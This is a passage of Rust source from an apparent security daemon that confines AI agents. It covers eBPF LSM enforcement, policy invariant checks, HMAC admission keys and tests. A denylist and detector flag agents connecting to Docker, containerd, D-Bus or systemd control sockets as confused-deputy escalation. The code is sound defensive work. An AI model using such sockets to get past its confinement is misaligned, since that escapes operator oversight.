    sequence: u64,
) -> Result<(), String> {
    let placeholder_assessment = lineage_placeholder_assessment("sequence_placeholder_assessment");
    let lineage = reg
        .data
        .lineages
        .entry(lineage_key.to_string())
        .or_insert_with(|| AgentLineage::new(observation, sequence, &placeholder_assessment));

    lineage
        .validate_sequence(sequence)
        .map_err(|err| err.to_string())?;
    lineage.last_seen_unix_secs = observation.observed_at_unix_secs;
    lineage.last_sequence = sequence;
    reg.save()
        .map_err(|err| format!("DENY_LINEAGE_STORE_FAILURE: {err}"))?;
    Ok(())
}

fn update_lineage_after_decision(
    reg: &mut LineageRegistry,
    lineage_key: &str,
    observation: &ObservationRecord,
    sequence: u64,
    assessment: &RiskAssessment,
    quota_reserved: bool,
) {
    let lineage = reg
        .data
        .lineages
        .entry(lineage_key.to_string())
        .or_insert_with(|| AgentLineage::new(observation, sequence, assessment));

    lineage.last_seen_unix_secs = observation.observed_at_unix_secs;
    lineage.last_sequence = sequence;
    lineage.max_assessed_risk = f64::max(lineage.max_assessed_risk, assessment.fused_risk);
    if !quota_reserved {
        lineage.decisions_seen += 1;
    }
    if let Err(err) = reg.save() {
        eprintln!("[lineage] DENY_LINEAGE_STORE_FAILURE for key={lineage_key}: {err}");
    }
}

// ---------------------------------------------------------------------------
// observed_risk_penalty — used by mcp_gateway
// ---------------------------------------------------------------------------

pub(crate) fn observed_risk_penalty(events: &[KernelTelemetryEvent]) -> f64 {
    events
        .iter()
        .fold(0.0, |acc, e| if e.denied { acc + 10.0 } else { acc + 1.0 })
}

// ---------------------------------------------------------------------------
// Z3 policy invariants
// ---------------------------------------------------------------------------

fn verify_z3_policy_invariants(
    agent_node: Option<&AgentNodePolicy>,
    proposal: &ClientProposal,
    assessment: &RiskAssessment,
    capability_profile: &CapabilityProfile,
) -> Result<()> {
    let Some(agent_node) = agent_node else {
        return Ok(());
    };
    if agent_node.invariants.is_empty() {
        return Ok(());
    }

    // SECURITY (JG-GAP-018): start from caller-supplied context_vars so operators
    // can pass custom variables for their own invariants, but then unconditionally
    // overwrite every daemon-authoritative variable with the daemon-computed value.
    // Using .insert() (not .or_insert()) prevents a caller from pre-populating a
    // reserved key (e.g. "fused_risk": 0.0) to suppress invariant enforcement.
    let mut context_vars = proposal.context_vars.clone();
    // Remove any caller-supplied values for reserved daemon-authoritative keys
    // before inserting the real computed values.
    const RESERVED_VARS: &[&str] = &[
        "observed_risk",
        "semantic_risk",
        "topology_risk",
        "fused_risk",
        "trust_score",
        "privilege_tier",
        "is_root",
        "declared_risk",
        "action_risk_score",
    ];
    for key in RESERVED_VARS {
        context_vars.remove(*key);
    }
    context_vars.insert("observed_risk".to_string(), assessment.observed_risk);
    context_vars.insert("semantic_risk".to_string(), assessment.semantic_risk);
    context_vars.insert("topology_risk".to_string(), assessment.topology_risk);
    context_vars.insert("fused_risk".to_string(), assessment.fused_risk);
    context_vars.insert("trust_score".to_string(), assessment.trust_score);
    context_vars.insert(
        "privilege_tier".to_string(),
        agent_node.privilege_tier as f64,
    );
    context_vars.insert(
        "is_root".to_string(),
        if capability_profile.is_root { 1.0 } else { 0.0 },
    );
    if let Some(declared) = assessment.declared_risk {
        context_vars.insert("declared_risk".to_string(), declared);
    }
    if let Some(action_risk) = proposal.action_risk_score {
        context_vars.insert("action_risk_score".to_string(), action_risk);
    }

    let config = Z3Config::new();
    let context = Z3Context::new(&config);
    let engine = PolicyEngine::new(&context);
    engine.verify_policy_invariants(&agent_node.invariants, &context_vars)
}

// ---------------------------------------------------------------------------
// eBPF LSM verdict path
// ---------------------------------------------------------------------------

fn env_flag_enabled(name: &str) -> bool {
    env_flag_value(name).unwrap_or(false)
}

fn env_flag_value(name: &str) -> Option<bool> {
    std::env::var(name)
        .map(|value| {
            let value = value.trim();
            value == "1"
                || value.eq_ignore_ascii_case("true")
                || value.eq_ignore_ascii_case("yes")
                || value.eq_ignore_ascii_case("on")
        })
        .ok()
}

fn enterprise_kernel_telemetry_required() -> bool {
    env_flag_enabled("JINNGUARD_ENTERPRISE")
}

fn jinnguard_safe_mode_enabled() -> bool {
    env_flag_value("JINNGUARD_SAFE_MODE").unwrap_or_else(|| {
        if enterprise_kernel_telemetry_required() {
            false
        } else {
            eprintln!(
                "[startup] JINNGUARD_SAFE_MODE unset; local development default is audit-only"
            );
            true
        }
    })
}

#[cfg(feature = "kernel_telemetry")]
fn start_lsm_verdict_loop(
    active_policy: Arc<Mutex<PolicyGeneration>>,
    telemetry_store: TelemetryStore,
    socket_path: &str,
    policy_epoch: Arc<std::sync::atomic::AtomicU64>,
) -> Result<()> {
    let enterprise_required = enterprise_kernel_telemetry_required();
    let safe_mode = jinnguard_safe_mode_enabled();
    let mut monitor = match ebpf_monitor::aya_backend::AyaLsmMonitor::load(safe_mode) {
        Ok(monitor) => monitor,
        Err(err) if enterprise_required => {
            return Err(anyhow::anyhow!(
                "fail-closed: enterprise startup requires kernel_telemetry, but AyaLsmMonitor::load() failed: {err}"
            ));
        }
        Err(err) => {
            eprintln!(
                "[eBPF LSM] kernel telemetry unavailable; continuing in userspace-only mode: {err}"
            );
            return Ok(());
        }
    };

    let policy_snapshot = active_policy.lock().unwrap().config.clone();
    monitor
        .configure_policy(&policy_snapshot, safe_mode, socket_path)
        .map_err(|err| {
            anyhow::anyhow!("fail-closed: failed to configure in-kernel LSM policy maps: {err}")
        })?;

    // Attach the hooks ONLY now that the in-kernel deny maps are fully populated.
    // Attaching before this point would leave a window in which a live hook
    // consults an empty policy map and fails OPEN. See THREAT_MODEL.md
    // (load-window fail-open) and AyaLsmMonitor::attach_all.
    monitor.attach_all().map_err(|err| {
        anyhow::anyhow!("fail-closed: failed to attach LSM hooks after policy load: {err}")
    })?;

    // LSM programs are now loaded, configured, and attached. Optionally shed the
    // privileges we no longer need (opt-in; never breaks enforcement).
    if capability_hardening::enabled() {
        capability_hardening::apply();
    }

    // Owned copy so the verdict loop can re-run configure_policy on hot-reload,
    // which needs the daemon socket path to keep the control socket allowlisted.
    let socket_path_owned = socket_path.to_string();
    thread::Builder::new()
        .name("jinn-lsm-verdict-loop".to_string())
        .spawn(move || {
            run_lsm_verdict_loop(
                monitor,
                active_policy,
                telemetry_store,
                safe_mode,
                socket_path_owned,
                policy_epoch,
            )
        })
        .map_err(|err| anyhow::anyhow!("failed to spawn LSM verdict loop: {err}"))?;
    println!("[eBPF LSM] Dedicated request/verdict loop started.");
    Ok(())
}

#[cfg(not(feature = "kernel_telemetry"))]
fn start_lsm_verdict_loop(
    _active_policy: Arc<Mutex<PolicyGeneration>>,
    _telemetry_store: TelemetryStore,
    _socket_path: &str,
    _policy_epoch: Arc<std::sync::atomic::AtomicU64>,
) -> Result<()> {
    if enterprise_kernel_telemetry_required() {
        return Err(anyhow::anyhow!(
            "fail-closed: enterprise startup requires the kernel_telemetry feature"
        ));
    }
    Ok(())
}

#[cfg(feature = "kernel_telemetry")]
fn run_lsm_verdict_loop(
    mut monitor: ebpf_monitor::aya_backend::AyaLsmMonitor,
    active_policy: Arc<Mutex<PolicyGeneration>>,
    telemetry_store: TelemetryStore,
    safe_mode: bool,
    socket_path: String,
    policy_epoch: Arc<std::sync::atomic::AtomicU64>,
) {
    use std::sync::atomic::Ordering;
    let path_cache = LsmPathResolutionCache::new();
    // The startup snapshot was already pushed into the kernel maps before attach,
    // at epoch 0; only a subsequent hot-reload (bumped epoch) needs a repopulate.
    let mut applied_epoch = policy_epoch.load(Ordering::Acquire);
    loop {
        // Hot-reload → kernel: if the active policy was swapped, repopulate the
        // in-kernel maps so the kernel floor enforces the new policy instead of
        // the startup snapshot (#64). Runs before the poll/idle-sleep so a reload
        // reaches the kernel within one loop cycle even under zero governed traffic.
        let current_epoch = policy_epoch.load(Ordering::Acquire);
        if current_epoch != applied_epoch {
            let snapshot = active_policy.lock().unwrap().config.clone();
            match monitor.configure_policy(&snapshot, safe_mode, &socket_path) {
                Ok(()) => {
                    applied_epoch = current_epoch;
                    eprintln!(
                        "[eBPF LSM] hot-reload: in-kernel policy maps updated to epoch {current_epoch}"
                    );
                }
                Err(err) => {
                    // Leave applied_epoch unchanged so we retry next cycle. Partial
                    // updates are fail-safe by construction (denylists insert-first,
                    // allowlists prune-first), so the floor never opens on failure.
                    eprintln!(
                        "[eBPF LSM] hot-reload: failed to repopulate kernel policy maps; \
                         kernel floor keeps enforcing the previous snapshot (fail-closed): {err}"
                    );
                }
            }
        }

        let requests = match monitor.poll_requests() {
            Ok(requests) => requests,
            Err(err) => {
                eprintln!("[eBPF LSM] request poll failed; kernel hooks remain fail-closed on timeout: {err}");
                thread::sleep(Duration::from_millis(10));
                continue;
            }
        };

        if requests.is_empty() {
            thread::sleep(Duration::from_millis(2));
            continue;
        }

        for mut request in requests {
            path_cache.resolve_request(&mut request);
            let policy_snapshot = active_policy.lock().unwrap().config.clone();
            let verdict = lsm_policy_verdict(&request, &policy_snapshot, safe_mode);
            let denied = matches!(verdict, Verdict::Deny);
            metrics::record_kernel_decision(denied);
            emit_lsm_decision_explanation(&request, verdict);
            // #58: surface confused-deputy attempts (governed connect to an
            // orchestrator/init control socket) for operator visibility. Detection
            // only; the enforcement decision already happened above and in-kernel.
            if let Some(alert) = classify_deputy_connect(&request, verdict) {
                alert.report();
            }

            {
                let mut store = telemetry_store.lock().unwrap();
                if request.ppid != 0 {
                    store.ppid_map.insert(request.pid, request.ppid);
                }
                let root_pid = store.root_pid(request.pid);
                store
                    .events
                    .entry(root_pid)
                    .or_default()
                    .push(KernelTelemetryEvent {
                        event_type: format!("{:?}", request.req_type),
                        resource: request.effective_path().to_string(),
                        denied,
                        ppid: request.ppid,
                    });
            }

            if let Err(err) = monitor.send_verdict(request.cookie, verdict) {
                eprintln!(
                    "[eBPF LSM] failed to write verdict for cookie={}: {}; verdict telemetry map update failed; enforcement decision is made in-kernel from policy maps",
                    request.cookie, err
                );
            }
        }
    }
}

#[cfg(feature = "kernel_telemetry")]
fn lsm_policy_verdict(request: &LsmRequest, policy: &PolicyConfig, safe_mode: bool) -> Verdict {
    let origin_verdict = if safe_mode {
        None
    } else {
        lsm_origin_gate_verdict(request)
    };
    let observation =
        explainability::observe_lsm_request(request, safe_mode || origin_verdict.is_none());

    if safe_mode {
        return Verdict::Allow;
    }

    if let Some(verdict) = origin_verdict {
        return verdict;
    }

    if observation.trust.0 < 0.5 {
        println!(
            "[JINNGUARD LOW TRUST] pid={} trust={}",
            request.pid, observation.trust.0
        );
    }

    if observation.risk == explainability::IntentRiskLevel::High {
        println!(
            "[JINNGUARD INTENT RISK] pid={} risk={:?} pattern={:?}",
            request.pid, observation.risk, observation.pattern
        );
    }

    if let Some(verdict) = lsm_intent_response_verdict(request, &observation.risk) {
        return verdict;
    }

    match request.req_type {
        LsmRequestType::Connect | LsmRequestType::SendMsg => {
            lsm_network_verdict(request, &policy.network_policy)
        }
        LsmRequestType::Execve => lsm_exec_verdict(request, policy),
        LsmRequestType::InodeCreate => lsm_path_denylist_verdict(
            request,
            policy,
            explainability::DenyReason::WriteNotAllowed,
            |node| &node.denied_write_paths,
        ),
        LsmRequestType::InodeUnlink => lsm_path_denylist_verdict(
            request,
            policy,
            explainability::DenyReason::WriteNotAllowed,
            |node| &node.denied_unlink_paths,
        ),
    }
}

#[allow(dead_code)] // used by the kernel_telemetry verdict path + tests
fn lsm_origin_gate_verdict(request: &LsmRequest) -> Option<Verdict> {
    let resource_path = request.effective_path();

    if is_protected_system_path(resource_path) {
        return Some(explainability::explain_deny(
            request,
            explainability::DenyReason::ProtectedSystemPath,
        ));
    }

    if is_trusted_process(request) {
        return Some(Verdict::Allow);
    }

    if request.is_interactive {
        return Some(Verdict::Allow);
    }

    if !path_is_governed(resource_path) {
        return Some(Verdict::Allow);
    }

    None
}

#[allow(dead_code)] // used by the kernel_telemetry verdict path + tests
fn lsm_intent_response_verdict(
    request: &LsmRequest,
    risk: &explainability::IntentRiskLevel,
) -> Option<Verdict> {
    if *risk == explainability::IntentRiskLevel::High
        && path_is_governed(request.effective_path())
        && explainability::is_agent_escalated(&explainability::compute_agent_identity(request))
    {
        return Some(explainability::explain_deny(
            request,
            explainability::DenyReason::PolicyViolation,
        ));
    }

    None
}

/// #58 — orchestrator/init control sockets whose connect, from a *governed*
/// agent, is a confused-deputy signal: the agent is reaching for a daemon that
/// holds ungoverned root authority (container runtimes, libvirt, the system
/// D-Bus, the systemd private socket). This is the user-space *detection* mirror
/// of the in-kernel denylist (#55, `ORCHESTRATOR_CONTROL_SOCKETS` in
/// `ebpf_monitor.rs`); the two lists must stay in sync — the
/// `deputy_socket_paths_match_kernel_denylist` test pins that.
const ORCHESTRATOR_CONTROL_SOCKETS: &[(&str, &str)] = &[
    ("/run/docker.sock", "docker"),
    ("/var/run/docker.sock", "docker"),
    ("/run/containerd/containerd.sock", "containerd"),
    ("/var/run/containerd/containerd.sock", "containerd"),
    ("/run/podman/podman.sock", "podman"),
    ("/var/run/podman/podman.sock", "podman"),
    ("/run/crio/crio.sock", "crio"),
    ("/var/run/crio/crio.sock", "crio"),
    ("/run/libvirt/libvirt-sock", "libvirt"),
    ("/var/run/libvirt/libvirt-sock", "libvirt"),
    ("/run/libvirt/libvirt-sock-ro", "libvirt"),
    ("/var/run/libvirt/libvirt-sock-ro", "libvirt"),
    ("/run/dbus/system_bus_socket", "dbus"),
    ("/var/run/dbus/system_bus_socket", "dbus"),
    ("/run/systemd/private", "systemd"),
    ("/var/run/systemd/private", "systemd"),
];

/// Return the orchestrator label if `path` is a known orchestrator/init control
/// socket, else `None`. Exact pathname match (mirrors the in-kernel denylist);
/// an abstract-namespace socket reads as "" and never matches.
#[allow(dead_code)] // used by the kernel_telemetry verdict path + tests
fn orchestrator_control_socket(path: &str) -> Option<&'static str> {
    ORCHESTRATOR_CONTROL_SOCKETS
        .iter()
        .find(|(socket, _)| *socket == path)
        .map(|(_, label)| *label)
}

/// A governed agent's attempt to reach an orchestrator/init control socket.
/// Surfaced for operator visibility regardless of the verdict — an `allow` is
/// the louder signal, since it means a confused-deputy path is still open.
#[derive(Debug, Clone, PartialEq, Eq)]
#[allow(dead_code)]
struct DeputyConnectAlert {
    orchestrator: &'static str,
    socket: String,
    denied: bool,
    pid: u32,
    process: Option<String>,
}

#[allow(dead_code)]
impl DeputyConnectAlert {
    /// Emit the operator-facing detection signal: a single greppable log line
    /// plus a Prometheus counter increment. Detection only — the enforcement
    /// decision is the kernel denylist's (#55); this never changes the verdict.
    fn report(&self) {
        println!(
            "[JINNGUARD DEPUTY ALERT] pid={} orchestrator={} socket={} verdict={} process={}",
            self.pid,
            self.orchestrator,
            self.socket,
            if self.denied { "DENY" } else { "ALLOW" },
            self.process.as_deref().unwrap_or("?"),
        );
        metrics::record_orchestrator_socket_attempt(self.orchestrator, self.denied);
    }
}

/// Classify a resolved LSM request as a deputy-socket connect attempt, if it is
/// one. Only AF_UNIX `Connect` requests to a known orchestrator socket qualify;
/// everything else (IP connects, execs, inode ops, ordinary unix sockets)
/// returns `None`.
#[allow(dead_code)] // used by the kernel_telemetry verdict path + tests
fn classify_deputy_connect(request: &LsmRequest, verdict: Verdict) -> Option<DeputyConnectAlert> {
    if request.req_type != LsmRequestType::Connect {
        return None;
    }
    if request.family as i32 != libc::AF_UNIX {
        return None;
    }
    let socket = request.effective_path();
    let orchestrator = orchestrator_control_socket(socket)?;
    Some(DeputyConnectAlert {
        orchestrator,
        socket: socket.to_string(),
        denied: matches!(verdict, Verdict::Deny),
        pid: request.pid,
        process: request.process_path.clone(),
    })
}

#[cfg(test)]
mod framed_io_tests {
    use super::{read_exact_with_timeout, TimedReadError};
    use std::time::Duration;
    use tokio::io::AsyncWriteExt;

    #[tokio::test]
    async fn uds_frame_read_times_out_on_partial_header() {
        let (mut client, mut server) = tokio::io::duplex(8);
        client
            .write_all(&[0, 0])
            .await
            .expect("write partial header");

        let mut header = [0u8; 5];
        let err = read_exact_with_timeout(&mut server, &mut header, Duration::from_millis(10))
            .await
            .expect_err("partial header should time out");
        assert!(matches!(err, TimedReadError::TimedOut), "got: {err:?}");
    }
}

#[cfg(test)]
mod deputy_detection_tests {
    use super::*;

    fn unix_connect(resource: &str) -> LsmRequest {
        LsmRequest {
            ppid: 0,
            cookie: 7,
            pid: 4242,
            req_type: LsmRequestType::Connect,
            source_program: 0,
            family: libc::AF_UNIX as u16,
            tty: None,
            is_interactive: false,
            process_path: Some("/usr/bin/agent".to_string()),
            resource: resource.to_string(),
            resolved_path: None,
            payload_preview: vec![],
        }
    }

    #[test]
    fn orchestrator_sockets_classify_to_their_label() {
        assert_eq!(
            orchestrator_control_socket("/run/docker.sock"),
            Some("docker")
        );
        // /var/run is a symlink to /run on most distros, but an agent may use
        // either literal path, so both are listed.
        assert_eq!(
            orchestrator_control_socket("/var/run/docker.sock"),
            Some("docker")
        );
        assert_eq!(
            orchestrator_control_socket("/run/containerd/containerd.sock"),
            Some("containerd")
        );
        assert_eq!(
            orchestrator_control_socket("/run/libvirt/libvirt-sock-ro"),
            Some("libvirt")
        );
        assert_eq!(
            orchestrator_control_socket("/run/dbus/system_bus_socket"),
            Some("dbus")
        );
        assert_eq!(
            orchestrator_control_socket("/run/systemd/private"),
            Some("systemd")
        );
    }

    #[test]
    fn non_orchestrator_paths_do_not_classify() {
        // Ordinary application sockets, the empty abstract-namespace read, and an
        // IP-style connect resource must all be ignored.
        assert_eq!(orchestrator_control_socket("/tmp/app.sock"), None);
        assert_eq!(orchestrator_control_socket("/run/myapp/app.sock"), None);
        assert_eq!(orchestrator_control_socket(""), None);
        assert_eq!(orchestrator_control_socket("10.0.0.1:80"), None);
        // A path that merely contains a known socket name but is not an exact
        // match must not classify (exact-match semantics, mirroring the kernel).
        assert_eq!(orchestrator_control_socket("/run/docker.sock.evil"), None);
        assert_eq!(orchestrator_control_socket("/home/x/run/docker.sock"), None);
    }

    #[test]
    fn classify_flags_denied_and_allowed_attempts() {
        let denied = classify_deputy_connect(&unix_connect("/run/docker.sock"), Verdict::Deny)
            .expect("docker connect must classify");
        assert_eq!(denied.orchestrator, "docker");
        assert_eq!(denied.socket, "/run/docker.sock");
        assert!(denied.denied);
        assert_eq!(denied.pid, 4242);
        assert_eq!(denied.process.as_deref(), Some("/usr/bin/agent"));

        // An ALLOW outcome is still reported — it is the louder signal (the
        // confused-deputy path was open).
        let allowed =
            classify_deputy_connect(&unix_connect("/run/podman/podman.sock"), Verdict::Allow)
                .expect("podman connect must classify");
        assert_eq!(allowed.orchestrator, "podman");
        assert!(!allowed.denied);
    }

    #[test]
    fn ordinary_unix_connect_is_not_a_deputy_alert() {
        assert!(classify_deputy_connect(&unix_connect("/tmp/app.sock"), Verdict::Allow).is_none());
    }

    #[test]
    fn non_unix_connect_is_not_a_deputy_alert() {
        // Same destination string but AF_INET — not a unix-socket connect.
        let mut req = unix_connect("/run/docker.sock");
        req.family = libc::AF_INET as u16;
        assert!(classify_deputy_connect(&req, Verdict::Deny).is_none());
    }

    #[test]
    fn non_connect_request_is_not_a_deputy_alert() {
        // An execve whose resource happens to look like a socket path must not be
        // misread as a connect attempt.
        let mut req = unix_connect("/run/docker.sock");
        req.req_type = LsmRequestType::Execve;
        assert!(classify_deputy_connect(&req, Verdict::Deny).is_none());
    }

    #[test]
    fn every_listed_socket_classifies_to_a_known_label() {
        // Pins the detection list to the kernel denylist's shape (#55,
        // ORCHESTRATOR_CONTROL_SOCKETS in ebpf_monitor.rs): exactly these labels,
        // every entry resolvable. If the kernel list changes, update both.
        let mut labels: Vec<&str> = ORCHESTRATOR_CONTROL_SOCKETS
            .iter()
            .map(|(path, label)| {
                assert_eq!(
                    orchestrator_control_socket(path),
                    Some(*label),
                    "listed socket {path} must classify to {label}"
                );
                *label
            })
            .collect();
        labels.sort_unstable();
        labels.dedup();
        assert_eq!(
            labels,
            [
                "containerd",
                "crio",
                "dbus",
                "docker",
                "libvirt",
                "podman",
                "systemd"
            ]
        );
    }

    #[test]
    fn report_increments_metric_with_labels() {
        let alert = classify_deputy_connect(&unix_connect("/run/crio/crio.sock"), Verdict::Deny)
            .expect("crio connect must classify");
        alert.report();
        let rendered = metrics::render();
        assert!(
            rendered.contains(
                "jinnguard_orchestrator_socket_attempts_total{orchestrator=\"crio\",verdict=\"deny\"}"
            ),
            "metric line missing from render:\n{rendered}"
        );
    }
}

#[cfg(feature = "kernel_telemetry")]
fn lsm_network_verdict(request: &LsmRequest, policy: &NetworkPolicy) -> Verdict {
    let resource = request.effective_path();
    if request.family as i32 == libc::AF_UNIX {
        if policy.unix_default_deny
            && !policy
                .allowed_unix_sockets
                .iter()
                .any(|allowed| resource == allowed)
        {
            return explainability::explain_deny(
                request,
                explainability::DenyReason::PolicyViolation,
            );
        }
        return Verdict::Allow;
    }

    let resource_ip = network_resource_ip(resource);
    if matches_network_entry(resource, resource_ip, &policy.denied_ips) {
        return explainability::explain_deny(request, explainability::DenyReason::PolicyViolation);
    }
    if policy.default_deny && !matches_network_entry(resource, resource_ip, &policy.allowed_ips) {
        return explainability::explain_deny(request, explainability::DenyReason::PolicyViolation);
    }
    Verdict::Allow
}

#[cfg(feature = "kernel_telemetry")]
fn network_resource_ip(resource: &str) -> &str {
    if let Some(rest) = resource.strip_prefix('[') {
        return rest.split(']').next().unwrap_or(resource);
    }
    resource
        .rsplit_once(':')
        .map(|(ip, _)| ip)
        .unwrap_or(resource)
}

#[cfg(feature = "kernel_telemetry")]
fn matches_network_entry(resource: &str, ip: &str, entries: &[String]) -> bool {
    entries.iter().any(|entry| {
        let entry = entry.trim();
        !entry.is_empty() && (resource == entry || ip == entry)
    })
}

#[allow(dead_code)] // used by the kernel_telemetry verdict path + tests
fn lsm_exec_verdict(request: &LsmRequest, policy: &PolicyConfig) -> Verdict {
    let path = request.effective_path();
    if let Some(verdict) = lsm_origin_gate_verdict(request) {
        return verdict;
    }

    if system_immunity::path_is_immune(path) {
        return Verdict::Allow;
    }

    let has_allowlist = policy
        .agent_nodes
        .values()
        .any(|node| !node.allowed_executables.is_empty());
    if has_allowlist
        && !policy
            .agent_nodes
            .values()
            .any(|node| path_matches_any(path, &node.allowed_executables))
    {
        return explainability::explain_deny(request, explainability::DenyReason::PolicyViolation);
    }
    Verdict::Allow
}

#[cfg(feature = "kernel_telemetry")]
fn lsm_path_denylist_verdict<F>(
    request: &LsmRequest,
    policy: &PolicyConfig,
    reason: explainability::DenyReason,
    denylist: F,
) -> Verdict
where
    F: Fn(&AgentNodePolicy) -> &Vec<String>,
{
    let path = request.effective_path();
    if policy
        .agent_nodes
        .values()
        .any(|node| path_matches_any(path, denylist(node)))
    {
        return explainability::explain_deny(request, reason);
    }
    Verdict::Allow
}

#[allow(dead_code)] // used by the kernel_telemetry verdict path + tests
fn path_matches_any(path: &str, patterns: &[String]) -> bool {
    patterns.iter().any(|pattern| {
        let pattern = pattern.trim();
        !pattern.is_empty() && (path == pattern || path.starts_with(pattern.trim_end_matches('/')))
    })
}

#[cfg(test)]
mod replay_guard_tests {
    use super::ReplayGuard;

    #[test]
    fn new_nonce_accepts_replay_rejects() {
        let mut g = ReplayGuard::with_capacity(8);
        assert!(g.observe(("a".to_string(), 1)), "first sight is new");
        assert!(!g.observe(("a".to_string(), 1)), "same nonce is a replay");
        assert!(g.observe(("a".to_string(), 2)), "next seq is new");
        // Per-agent namespacing: same seq, different agent, is not a replay.
        assert!(g.observe(("b".to_string(), 1)));
    }

    #[test]
    fn capacity_is_bounded_and_evicts_fifo() {
        let cap = 4;
        let mut g = ReplayGuard::with_capacity(cap);
        for seq in 0..1000u64 {
            assert!(g.observe(("agent".to_string(), seq)));
        }
        // Memory never grows past the cap, no matter how many nonces are seen.
        assert_eq!(g.len(), cap, "replay cache must stay bounded at capacity");
        // The most-recent `cap` nonces are still remembered as replays.
        assert!(!g.observe(("agent".to_string(), 999)));
        // An evicted (old) nonce is outside the window — accepted again (the
        // documented bounded-window trade-off, not unbounded memory).
        assert!(g.observe(("agent".to_string(), 0)));
    }
}

#[cfg(test)]
mod socket_startup_tests {
    use super::remove_stale_unix_socket;
    use std::io::Write;
    use std::os::unix::net::UnixListener;

    fn temp_path(name: &str) -> std::path::PathBuf {
        let mut path = std::env::temp_dir();
        path.push(format!(
            "jinnguard_socket_startup_{name}_{}",
            std::process::id()
        ));
        path
    }

    #[test]
    fn remove_stale_unix_socket_removes_only_socket_nodes() {
        let path = temp_path("sock");
        let _ = std::fs::remove_file(&path);
        let listener = UnixListener::bind(&path).unwrap();
        drop(listener);

        remove_stale_unix_socket(path.to_str().unwrap()).unwrap();

        assert!(!path.exists());
    }

    #[test]
    fn remove_stale_unix_socket_refuses_regular_file() {
        let path = temp_path("file");
        let _ = std::fs::remove_file(&path);
        let mut file = std::fs::File::create(&path).unwrap();
        file.write_all(b"do not delete").unwrap();
        drop(file);

        let err = remove_stale_unix_socket(path.to_str().unwrap())
            .unwrap_err()
            .to_string();

        assert!(err.contains("refusing to remove non-socket"), "got: {err}");
        assert!(path.exists(), "regular file must not be removed");
        let _ = std::fs::remove_file(path);
    }
}

#[cfg(test)]
mod exit_code_tests {
    use super::exit_codes;

    #[test]
    fn fatal_line_is_machine_parseable() {
        let line = exit_codes::format_fatal(
            exit_codes::EX_CONFIG,
            "SECRET_MISSING",
            "No HMAC secret. Use --secret-file",
        );
        // Stable, greppable shape: `code=<n> kind=<KIND> msg="..."`.
        assert!(line.starts_with("jinnguard: fatal "));
        assert!(line.contains("code=78"));
        assert!(line.contains("kind=SECRET_MISSING"));
        // Message is quoted (Debug) so embedded spaces don't break parsing.
        assert!(line.contains(r#"msg="No HMAC secret. Use --secret-file""#));
    }

    #[test]
    fn hardening_never_drops_a_required_capability() {
        use super::capability_hardening::{DROP_FROM_BOUNDING_SET, RETAINED_CAPS};
        for (_, drop_cap) in DROP_FROM_BOUNDING_SET {
            assert!(
                !RETAINED_CAPS.iter().any(|(_, keep)| keep == drop_cap),
                "drop list must never include a capability the daemon needs at runtime"
            );
        }
        // No duplicate cap numbers in the drop list.
        let mut nums: Vec<i32> = DROP_FROM_BOUNDING_SET.iter().map(|(_, c)| *c).collect();
        nums.sort_unstable();
        let len = nums.len();
        nums.dedup();
        assert_eq!(nums.len(), len, "drop list must not contain duplicates");
    }

    #[test]
    fn effective_retained_mask_keeps_required_drops_dangerous() {
        use super::capability_hardening::{retained_mask, DROP_FROM_BOUNDING_SET, RETAINED_CAPS};
        let mask = retained_mask();
        // Every retained capability's bit is set in the effective-set mask…
        for (name, cap) in RETAINED_CAPS {
            assert!(
                mask & (1u64 << cap) != 0,
                "retained mask must keep {name} (cap {cap}) the daemon needs at runtime"
            );
        }
        // …and every bounding-set drop is also cleared from the effective mask,
        // so a deprivileged daemon can neither hold nor re-acquire it.
        for (name, cap) in DROP_FROM_BOUNDING_SET {
            assert!(
                mask & (1u64 << cap) == 0,
                "retained mask must not keep dropped capability {name} (cap {cap})"
            );
        }
    }

    #[test]
    fn startup_failure_codes_are_distinct() {
        let codes = [
            exit_codes::EX_UNAVAILABLE,
            exit_codes::EX_SOFTWARE,
            exit_codes::EX_CONFIG,
        ];
        let mut sorted = codes.to_vec();
        sorted.sort_unstable();
        sorted.dedup();
        assert_eq!(sorted.len(), codes.len(), "exit codes must be distinct");
    }
}

#[cfg(test)]
mod admission_key_tests {
    use super::{
        try_load_admission_keyset, valid_agent_secret_id, AdmissionKeyMatch, AdmissionKeyset,
        AgentSecretStore, EnvelopeKeyMatch, PreviousAdmissionKey,
    };
    use hmac::{Hmac, KeyInit, Mac};
    use sha2::Sha256;
    use std::collections::HashMap;
    use std::fs;
    use ts_wire::SignedEnvelope;

    fn signed_envelope(payload: &str, secret: &[u8]) -> SignedEnvelope {
        let mut mac = Hmac::<Sha256>::new_from_slice(secret).unwrap();
        mac.update(payload.as_bytes());
        SignedEnvelope {
            payload: payload.to_string(),
            signature: hex::encode(mac.finalize().into_bytes()),
        }
    }

    fn temp_dir(name: &str) -> std::path::PathBuf {
        let mut path = std::env::temp_dir();
        path.push(format!(
            "jinnguard_agent_hmac_{name}_{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&path);
        fs::create_dir_all(&path).expect("create temp dir");
        path
    }

    #[test]
    fn current_hmac_key_is_accepted() {
        let keys = AdmissionKeyset::new(b"current-secret".to_vec(), None).unwrap();
        let envelope = signed_envelope(r#"{"sequence_counter":1}"#, b"current-secret");

        assert_eq!(
            keys.verify_envelope_at(&envelope, 100),
            Some(AdmissionKeyMatch::Current)
        );
    }

    #[test]
    fn previous_hmac_key_is_accepted_during_grace() {
        let keys = AdmissionKeyset::new(
            b"current-secret".to_vec(),
            Some(PreviousAdmissionKey {
                secret: b"previous-secret".to_vec(),
                valid_until_epoch_secs: 200,
            }),
        )
        .unwrap();
        let envelope = signed_envelope(r#"{"sequence_counter":1}"#, b"previous-secret");

        assert_eq!(
            keys.verify_envelope_at(&envelope, 199),
            Some(AdmissionKeyMatch::Previous)
        );
    }

    #[test]
    fn previous_hmac_key_is_rejected_after_grace() {
        let keys = AdmissionKeyset::new(
            b"current-secret".to_vec(),
            Some(PreviousAdmissionKey {
                secret: b"previous-secret".to_vec(),
                valid_until_epoch_secs: 200,
            }),
        )
        .unwrap();
        let envelope = signed_envelope(r#"{"sequence_counter":1}"#, b"previous-secret");

        assert_eq!(keys.verify_envelope_at(&envelope, 201), None);
    }

    #[test]
    fn partial_rotation_config_is_rejected_before_secret_loading() {
        let err = try_load_admission_keyset(None, Some("/missing/previous"), None)
            .expect_err("partial rotation config should be rejected");

        assert!(err.to_string().contains("--previous-secret-file"));
    }

    #[test]
    fn previous_hmac_key_must_differ_from_current() {
        let err = AdmissionKeyset::new(
            b"same-secret".to_vec(),
            Some(PreviousAdmissionKey {
                secret: b"same-secret".to_vec(),
